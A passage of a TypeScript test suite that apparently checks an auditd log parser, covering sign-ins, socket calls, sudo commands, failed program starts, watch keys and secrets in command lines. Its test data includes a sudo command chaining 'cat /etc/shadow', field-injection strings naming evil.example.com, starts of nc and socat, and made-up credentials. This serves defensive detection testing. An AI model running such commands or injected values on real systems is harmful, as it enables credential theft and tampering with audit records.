  const inet = (address: string, port: number): string =>
    bytes(2, 0, port >> 8, port & 255, ...address.split(".").map(Number), 0, 0, 0, 0, 0, 0, 0, 0);
  /** 2001:db8::<last> */
  const inet6 = (last: number, port: number): string =>
    bytes(
      10,
      0,
      port >> 8,
      port & 255,
      0,
      0,
      0,
      0,
      0x20,
      1,
      0x0d,
      0xb8,
      ...Array(11).fill(0),
      last,
      0,
      0,
      0,
      0,
    );
  const stamp = (n: number): string => `msg=audit(${T0 + n}.000:${n + 1}):`;

  interface Call {
    syscall?: string;
    saddr?: string;
    key?: string;
    exe?: string;
    comm?: string;
    copies?: boolean; // the enriched log format
  }
  const call = (c: Call, n = 0): string => {
    const { syscall = "42", saddr = inet(REMOTE, 443), key = '"net"', copies } = c;
    const { exe = '"/opt/agent"', comm = '"agent"' } = c;
    const more = (text: string): string => (copies ? `${GS}${text}` : "");
    return [
      `node=web01 type=SYSCALL ${stamp(n)} arch=c000003e syscall=${syscall} success=yes exit=0 pid=80 ` +
        `auid=1001 uid=1001 comm=${comm} exe=${exe} key=${key}` +
        more('ARCH=x86_64 SYSCALL=call AUID="dana" UID="dana"'),
      `node=web01 type=SOCKADDR ${stamp(n)} saddr=${saddr}` +
        more(`SADDR={ saddr_fam=inet laddr=${REMOTE} lport=443 }`),
    ].join("\n");
  };
  const signIn = (event: ReturnType<typeof parseAuditdLog>["events"][number]) =>
    parseLoginEvent({ ...event, relatedFindingIds: [], sourceScreenshots: [] });
  const parse = (...records: string[]) => parseAuditdLog(records.join("\n"));
  const refused = (acct: string, copies = ""): string =>
    `node=web01 type=USER_LOGIN ${stamp(0)} pid=80 uid=0 auid=4294967295 msg='op=login acct=${acct} ` +
    `exe="/usr/sbin/sshd" hostname=? addr=${REMOTE} terminal=sshd res=failed'${copies}`;

  it.each(["", `${GS}UID="root" AUID="unset"`])(
    "shows the encoded account of a refused sign-in as text (copies: %j)",
    (copies) => {
      const [event] = parse(refused(encoded("(invalid user)"), copies)).events;
      expect(event.description).toContain("acct=(invalid user) |");
      expect(event).toMatchObject({ severity: "Medium", mitreTechniques: expect.arrayContaining(["T1110"]) });
      expect(event.canonical?.account?.id).toBe("(invalid user)");
      expect(signIn(event)).toMatchObject({
        account: "(invalid user)",
        host: "web01",
        outcome: "failed",
        sourceIp: REMOTE,
      });
    },
  );

  it("does not read fields out of an encoded account", () => {
    const acct = "x | addr=198.51.100.1 | res=success";
    const [event] = parse(refused(encoded(acct))).events;
    expect(event.srcIp).toBe(REMOTE);
    expect(signIn(event)).toMatchObject({ account: acct, outcome: "failed", sourceIp: REMOTE });
  });

  it.each(["dana", "deadbeef", "c3a9"])("keeps the quoted account %s as written", (acct) => {
    expect(parse(refused(`"${acct}"`)).events[0].canonical?.account?.id).toBe(acct);
  });

  it("shows the encoded path and name of a program as text", () => {
    const { events, iocs } = parse(call({ exe: encoded("/tmp/x (deleted)"), comm: encoded("my agent") }));
    expect(events[0]).toMatchObject({ path: "/tmp/x (deleted)", processName: "x (deleted)" });
    expect(events[0].description).toContain("| exe=/tmp/x (deleted) |");
    expect(iocs.map((i) => i.value)).toEqual(
      expect.arrayContaining(["/tmp/x (deleted)", "x (deleted)", "my agent"]),
    );
  });

  it("reads an enriched connection like the raw one", () => {
    const enriched = parse(call({ copies: true }));
    const [event] = enriched.events;
    expect([event.srcIp, event.dstIp, event.port]).toEqual([undefined, REMOTE, 443]);
    expect(event.description).toMatch(/ key=net @ web01$/);
    expect(enriched.iocs.map((i) => i.value)).toContain(REMOTE);
    expect(event.description).toBe(parse(call({})).events[0].description);
    const stored = { ...event, id: "e1", relatedFindingIds: [], sourceScreenshots: [] };
    const graph = buildEvidenceGraph({ ...emptyState("c1"), forensicTimeline: [stored] });
    const flow = graph.edges.find((e) => e.type === "network_flow");
    expect(graph.nodes.find((n) => n.id === flow?.target)?.label).toBe(`${REMOTE}:443`);
  });

  it("does not take the readable copies for an audit key", () => {
    const [raw] = parse(call({ key: "(null)" })).events;
    const [event] = parse(call({ key: "(null)", copies: true })).events;
    expect([event.severity, event.description]).toEqual(["Info", raw.description]);
    expect(event.description).not.toContain("key=");
  });

  it("reads the failed result of an enriched kernel record", () => {
    const record = `node=web01 type=CONFIG_CHANGE ${stamp(0)} auid=1001 ses=2 op=add_rule key="net" list=4 res=0`;
    const [event] = parse(`${record}${GS}AUID="dana"`).events;
    expect(event.description).toContain("| res=failed");
    expect(event.severity).toBe("High");
  });

  it("does not read fields out of the readable path of a unix socket", () => {
    const path = "/tmp/x addr=198.51.100.9 hostname=evil.example.com";
    const copy = `${GS}SADDR={ saddr_fam=local path=${path} }`;
    const saddr = `${bytes(1, 0)}${encoded(path)}00${copy}`;
    const { events, iocs } = parse(call({ saddr }));
    expect([events[0].srcIp, events[0].dstIp, events[0].port]).toEqual([undefined, undefined, undefined]);
    expect(events[0].description).not.toMatch(/198\.51\.100\.9|evil/);
    expect(iocs.map((i) => i.value).filter((v) => /198\.51|evil/.test(v))).toEqual([]);
  });

  const CONNECTS = ["connect", "42", "203"];
  const SENDS = ["sendto", "44", "206", "sendmsg", "46", "211", "sendmmsg", "307", "269"];
  it.each([...CONNECTS, ...SENDS])("stores the address of system call %s as the destination", (syscall) => {
    const [event] = parse(call({ syscall })).events;
    expect([event.srcIp, event.dstIp, event.port]).toEqual([undefined, REMOTE, 443]);
    expect(event.canonical?.network).toEqual({ destination: { address: REMOTE, port: 443 } });
    expect(canonicalConformanceIssues(event.canonical)).toEqual([]);
  });

  it.each(["accept", "43", "202", "accept4", "288", "242", "recvfrom", "45", "207"])(
    "stores the address of system call %s as the source",
    (syscall) => {
      const [event] = parse(call({ syscall })).events;
      expect([event.srcIp, event.dstIp]).toEqual([REMOTE, undefined]);
    },
  );

  it.each([
    ["bind", inet("0.0.0.0", 4444), "0.0.0.0:4444", 4444],
    ["49", inet("10.0.0.8", 4444), "10.0.0.8:4444", 4444],
    ["200", inet6(8, 4444), "[2001:db8::8]:4444", 4444],
    ["bind", inet6(0, 4444), "[2001:db8::0]:4444", 4444],
    ["49", inet("192.0.2.7", 0), "192.0.2.7:0", undefined], // the system picks the port
  ])("shows system call %s as bound to its own address (%s)", (syscall, saddr, shown, port) => {
    const { events, iocs } = parse(call({ syscall, saddr }));
    expect(events[0].description).toBe(
      `auditd syscall (SYSCALL) — acct=1001 | exe=/opt/agent | bound to ${shown} key=net @ web01`,
    );
    expect([events[0].srcIp, events[0].dstIp, events[0].port]).toEqual([undefined, undefined, port]);
    expect(events[0].canonical?.network).toBeUndefined();
    expect(events[0].canonical?.labelAddresses).toBeUndefined();
    expect(iocs.filter((i) => i.type === "ip")).toEqual([]);
    expect(canonicalConformanceIssues(events[0].canonical)).toEqual([]);
  });

  it("keeps binds to two own addresses apart, and joins one address on many ports", () => {
    const bind = (address: string, port: number, n: number) =>
      call({ syscall: "49", saddr: inet(address, port) }, n);
    const own = [bind("192.0.2.7", 4444, 0), bind("192.0.2.8", 4444, 1), bind("192.0.2.7", 5555, 2)];
    expect(parse(...own).events.map((e) => e.count ?? 1)).toEqual([2, 1]);
  });

  it("grades a refused sign-in of the event report, which names the login user and not the account", () => {
    const [event] = parse("1. 03/13/2026 10:00:00 235 USER_LOGIN unset no").events;
    expect(event).toMatchObject({ severity: "Medium", mitreTechniques: ["T1110"] });
  });
});

describe("parseAuditdLog — sudo, failed starts and watch keys of a collector record (#4238)", () => {
  const LAYOUT = " redactors= terminal=pts/0 res=success containerid=";
  const sudo = (cmd: string, { after = `"${LAYOUT}`, serial = 1 } = {}): string =>
    `type=USER_CMD audit(1764928800.123:${serial}): SchemaVersion="1" node=db01 pid=10 user=dana uid=1001 acct=1001 cwd="/srv" cmd="${cmd}${after}`;
  const rawSudo = (value: string): string =>
    `node=db01 type=USER_CMD msg=audit(1764928800.123:1): pid=10 uid=1001 auid=1001 ses=3 msg='cwd="/srv" cmd=${value} terminal=pts/0 res=success'`;
  const hex = (text: string): string => Buffer.from(text).toString("hex").toUpperCase();
  const parse = (...records: string[]) => parseAuditdLog(records.join("\n"));
  const HARMFUL = 'sh -c echo "x" ; cat /etc/shadow';

  it("stores and grades the whole sudo command, as the raw record does", () => {
    const [event] = parse(sudo(HARMFUL)).events;
    expect(event.canonical?.process?.commandLine).toBe(HARMFUL);
    expect(event.description).toBe(
      `auditd User-run command (sudo) (USER_CMD) — acct=dana | cmd=${HARMFUL} term=pts/0 @ db01`,
    );
    expect(event.severity).toBe("Medium");
    expect(event.mitreTechniques).toContain("T1003.008");
    const [raw] = parse(rawSudo(hex(HARMFUL))).events;
    // The raw record holds no account name (#4250).
    expect([raw.description, raw.severity]).toEqual([
      event.description.replace("acct=dana", "acct=1001"),
      event.severity,
    ]);
  });

  it("does not read the words of a sudo command as fields of the record", () => {
    const cmd =
      'sh -c echo "x" addr=198.51.100.9 hostname=evil.example.test res=failed key=k1 terminal=pts/9';
    const { events, iocs } = parse(sudo(cmd));
    expect(events[0].description).toBe(
      `auditd User-run command (sudo) (USER_CMD) — acct=dana | cmd=${cmd} term=pts/0 @ db01`,
    );
    expect(events[0].canonical?.event.outcome).toBeUndefined();
    expect(events[0].srcIp).toBeUndefined();
    expect(iocs.map((i) => i.value)).not.toContain("198.51.100.9");
    expect(iocs.map((i) => i.value)).not.toContain("evil.example.test");
  });

  it("reads the terminal and the refusal the record states after the sudo command", () => {
    const after = '" redactors= terminal=pts/0 res=failed containerid=';
    const [event] = parse(sudo('sh -c echo "x" res=success', { after })).events;
    expect(event.description).toContain(" | res=failed term=pts/0");
    expect(event.canonical?.event.outcome).toBe("failed");
  });

  it("gives two sudo commands that are alike up to the first quote two rows", () => {
    const commands = ['sh -c echo "a" >> /srv/a', 'sh -c echo "b" >> /srv/b'];
    const { events } = parse(...commands.map((c, i) => sudo(c, { serial: i + 1 })));
    expect(events.map((e) => e.canonical?.process?.commandLine).sort()).toEqual(commands);
  });

  it("keeps a sudo command that holds the end name itself whole", () => {
    const cmd = 'sh -c echo " redactors= x"; cat /etc/shadow';
    const [event] = parse(sudo(cmd)).events;
    expect(event.canonical?.process?.commandLine).toBe(cmd);
    expect(event.severity).toBe("Medium");
  });

  it.each([
    ["quoted", '"id"', "id"],
    ["hex", hex("id -u dana"), "id -u dana"],
  ])("reads a raw sudo record as before: %s", (_form, value, command) => {
    const [event] = parse(rawSudo(value)).events;
    expect(event.description).toBe(
      `auditd User-run command (sudo) (USER_CMD) — acct=1001 | cmd=${command} term=pts/0 @ db01`,
    );
  });

  // A start that failed: the collector folds it into one record, raw auditd writes two.
  const collectorStart = (name: string, serial = 1, more = "syscall=execve success=no exit=-2"): string =>
    `type=AUOMS_EXECVE audit(1764928800.123:${serial}): SchemaVersion="1" node=db01 ${more} pid=10 user=dana uid=1001 comm="agent" exe="/opt/agent" name="${name}" proctitle=agent --run redactors= containerid=`;
  const rawStart = (name: string, serial = 1, more = "syscall=59 success=no exit=-2"): string =>
    [
      `node=db01 type=SYSCALL msg=audit(1764928800.123:${serial}): arch=c000003e ${more} pid=10 uid=1001 comm="agent" exe="/opt/agent"`,
      `node=db01 type=PATH msg=audit(1764928800.123:${serial}): item=0 name=${name === "(null)" ? name : `"${name}"`} nametype=UNKNOWN`,
    ].join("\n");
  const FORMS: [string, typeof collectorStart][] = [
    ["collector", collectorStart],
    ["raw", rawStart],
  ];
  const targets = (events: ReturnType<typeof parse>["events"]): [string, number][] =>
    events
      .map((e): [string, number] => [/ target=(\S+)/.exec(e.description)?.[1] ?? "", e.count ?? 1])
      .sort();

  it.each(FORMS)("names the program that could not be started, one row each (%s)", (_form, start) => {
    const { events } = parse(start("/tmp/.x/updater", 1), start("/usr/bin/socat", 2));
    expect(targets(events)).toEqual([
      ["/tmp/.x/updater", 1],
      ["socat", 1],
    ]);
    for (const event of events) expect(event.description).toMatch(/ \| target=\S+ \| res=failed/);
  });

  it.each(FORMS)("counts a search through the system program folders on one row (%s)", (_form, start) => {
    const folders = ["/usr/local/sbin", "/usr/local/bin", "/usr/sbin", "/usr/bin", "/sbin", "/bin"];
    const { events } = parse(...folders.map((folder, i) => start(`${folder}/nc`, i + 1)));
    expect(targets(events)).toEqual([["nc", 6]]);
  });

  it.each(FORMS)("keeps one name in two other folders apart (%s)", (_form, start) => {
    const { events } = parse(start("/opt/a/tool", 1), start("/opt/b/tool", 2), start("./tool", 3));
    expect(targets(events)).toEqual([
      ["./tool", 1],
      ["/opt/a/tool", 1],
      ["/opt/b/tool", 1],
    ]);
  });

  it("adds no indicator and no file for a collector program that could not be started", () => {
    const { events, iocs } = parse(collectorStart("/tmp/.x/updater"));
    expect(iocs.map((i) => i.value)).not.toContain("/tmp/.x/updater");
    expect(events[0].canonical?.file).toBeUndefined();
  });

  it.each([
    ["a collector start with no name", collectorStart("(null)")],
    ["a raw start with no name", rawStart("(null)")],
    ["a start that worked", collectorStart("/opt/a/tool", 1, "syscall=execve success=yes exit=0")],
    ["a refused file open", rawStart("/etc/shadow", 1, "syscall=257 success=no exit=-13")],
    [
      "a start with its own command",
      collectorStart("/opt/a/tool").replace("proctitle=agent", 'cmdline="./t"'),
    ],
  ])("shows no target for %s", (_case, record) => {
    const { events } = parse(record);
    expect(events).toHaveLength(1);
    expect(events[0].description).not.toContain("target=");
  });

  const watched = (key: string): string =>
    `type=AUOMS_SYSCALL audit(1764928800.123:1): SchemaVersion="1" node=db01 syscall=openat success=yes exit=3 pid=10 user=dana uid=1001 comm="cat" exe="/usr/bin/cat" key=${key} proctitle=cat /srv/payroll.csv redactors= containerid=`;
  const rawWatched = (key: string): string =>
    `node=db01 type=SYSCALL msg=audit(1764928800.123:1): arch=c000003e syscall=257 success=yes exit=3 pid=10 uid=1001 comm="cat" exe="/usr/bin/cat" key=${key}`;

  it.each([
    ["an administrator's key", watched('"payroll"'), "Low"],
    ["an administrator's key beside the collector's own", watched('"auoms,payroll"'), "Low"],
    ["the collector's own key", watched('"auoms"'), "Info"],
    ["no key", watched("(null)"), "Info"],
    ["a raw record with a key", rawWatched('"payroll"'), "Low"],
    ["a raw record with the collector's key", rawWatched('"auoms"'), "Low"],
    ["a raw record with no key", rawWatched("(null)"), "Info"],
  ])("grades a system call with %s", (_case, record, severity) => {
    expect(parse(record).events[0].severity).toBe(severity);
  });
});

// #4250: a collector sudo row showed the number only, and two watch keys showed as one hex text.
describe("parseAuditdLog — the sudo account name and several watch keys (#4250)", () => {
  const parse = (...records: string[]) => parseAuditdLog(records.join("\n"));
  const only = (record: string) => {
    const { events } = parse(record);
    expect(events).toHaveLength(1);
    return events[0];
  };
  const sudo = (user: string, cmd = "cat /etc/hostname"): string =>
    `type=USER_CMD audit(1764928800.123:1): SchemaVersion="1" node=db01 pid=10 user=${user} uid=1001 acct=1001 cwd="/srv" cmd="${cmd}" redactors= terminal=pts/0 res=success containerid=`;

  it("names the account of a collector sudo record that holds its name", () => {
    const event = only(sudo("dana"));
    expect(event.description).toContain("(USER_CMD) — acct=dana | cmd=cat /etc/hostname");
    expect(event.canonical?.account).toEqual({ id: "dana", name: "dana" });
  });

  it.each(["unknown-uid(1001)", "unset"])("keeps the number when the name is %s", (user) => {
    expect(only(sudo(user)).description).toContain("— acct=1001 |");
  });

  it("does not take the account from the words of the command", () => {
    const record = sudo("unset", 'sh -c echo "x" user=mallory');
    expect(only(record).description).toContain("— acct=1001 |");
  });

  it("does not take the account from the working folder of a readable record", () => {
    const record = `node=db01 type=USER_CMD msg=audit(03/21/26 08:15:30.250:7001) : pid=500 uid=dana auid=dana ses=4 msg='cwd=/srv/x user=mallory cmd=id terminal=pts/1 res=success' `;
    expect(only(record).description).toContain("— acct=dana |");
  });

  const hex = (...keys: string[]): string => Buffer.from(keys.join("\u0001")).toString("hex").toUpperCase();
  const stamp = "msg=audit(1764928800.123:1):";
  const syscall = (key: string): string =>
    `node=web01 type=SYSCALL ${stamp} arch=c000003e syscall=257 success=yes exit=3 pid=10 uid=1001 comm="cat" exe="/usr/bin/cat" key=${key}`;
  const config = (key: string): string =>
    `node=web01 type=CONFIG_CHANGE ${stamp} auid=1001 ses=2 op=add_rule key=${key} list=4 res=1`;

  it.each([
    ["SYSCALL", syscall, "Low"],
    ["CONFIG_CHANGE", config, "High"],
  ])("shows each key of a %s record with two keys", (_type, record, severity) => {
    const event = only(record(hex("payroll", "finance")));
    expect(event.description).toContain(" key=payroll,finance @ web01");
    expect(event.severity).toBe(severity);
  });

  it("shows each of three keys, one of them with a space", () => {
    const event = only(syscall(hex("payroll", "month end", "finance")));
    expect(event.description).toContain(" key=payroll,month end,finance @ web01");
  });

  it.each([
    ['"deadbeef"', "deadbeef"],
    ["deadbeef", "deadbeef"],
    ["706179726F6C6C", "706179726F6C6C"],
    ["706179726F6C6C016", "706179726F6C6C016"],
    [`"${hex("a", "b")}"`, hex("a", "b")],
  ])("leaves a single key as it is: %s", (key, shown) => {
    expect(only(syscall(key)).description).toContain(` key=${shown} @ web01`);
  });

  // The collector's own key is matched by name, so each key of the joined text has to be seen.
  it.each([
    ["auoms", "payroll"],
    ["payroll", "auoms"],
  ])("grades a collector system call with the joined keys %s and %s as watched", (first, second) => {
    const event = only(
      `type=AUOMS_SYSCALL audit(1764928800.123:1): SchemaVersion="1" node=db01 syscall=openat success=yes exit=3 pid=10 user=dana uid=1001 comm="cat" exe="/usr/bin/cat" key=${hex(first, second)} proctitle=cat /srv/payroll.csv redactors= containerid=`,
    );
    expect(event.description).toContain(` key=${first},${second}`);
    expect(event.severity).toBe("Low");
  });
});

// #4254: a command with a secret was Low from the audit log and Medium from the shell history.
describe("parseAuditdLog — a secret in a command", () => {
  const STAMP = "msg=audit(1717200000.000:9):";
  const PW = ["Made", "Up", "Value", "77x"].join("");
  const uri = (scheme: string, password: string): string =>
    [scheme, "://svc:", password, "@store.example.com:7001/x"].join("");
  const hex = (s: string): string => Buffer.from(s).toString("hex").toUpperCase();
  const FORMS: [string, (command: string) => string][] = [
    [
      "an EXECVE record",
      (c) => {
        const args = c.split(" ").map((a, i) => `a${i}="${a}"`);
        return `type=EXECVE ${STAMP} argc=${args.length} ${args.join(" ")}`;
      },
    ],
    [
      "a process title in hex",
      (c) =>
        `type=SYSCALL ${STAMP} arch=c000003e syscall=59 success=yes exit=0 pid=71 auid=1000 uid=0 comm="tool" exe="/usr/bin/tool" key="exec"\n` +
        `type=PROCTITLE ${STAMP} proctitle=${hex(c)}`,
    ],
    [
      "a sudo command",
      (c) =>
        `type=USER_CMD ${STAMP} pid=71 uid=1000 auid=1000 ses=3 msg='cwd="/" cmd=${hex(c)} terminal=pts/0 res=success'`,
    ],
  ];
  const only = (record: string) => {
    const { events } = parseAuditdLog(record);
    expect(events).toHaveLength(1);
    return events[0];
  };

  it.each(FORMS)("is Medium with T1552.001 in %s", (_name, record) => {
    for (const command of [
      `tool --dsn ${uri("mysql", PW)}`,
      `tool --queue ${uri("amqps", PW)}`,
      `tool --key ${["AK", "IA", "FAKEFAKEFAKEWXYZ"].join("")}`,
    ]) {
      const e = only(record(command));
      expect(e.severity, command).toBe("Medium");
      expect(e.mitreTechniques, command).toContain("T1552.001");
    }
  });

  it.each([
    "run-parts /etc/cron.hourly",
    "kubectl get secret app-tls-cert -n web",
    "docker secret ls",
    "certbot renew --quiet",
    "vault token lookup",
    "mysql -u app -h db.example.com",
    `tool --dsn ${uri("mysql", "$DB_PASSWORD")}`,
    `tool --dsn ${uri("sqlserver", "********")}`,
  ])("leaves the grade of an ordinary command: %s", (command) => {
    const e = only(FORMS[0][1](command));
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1552.001");
  });
});
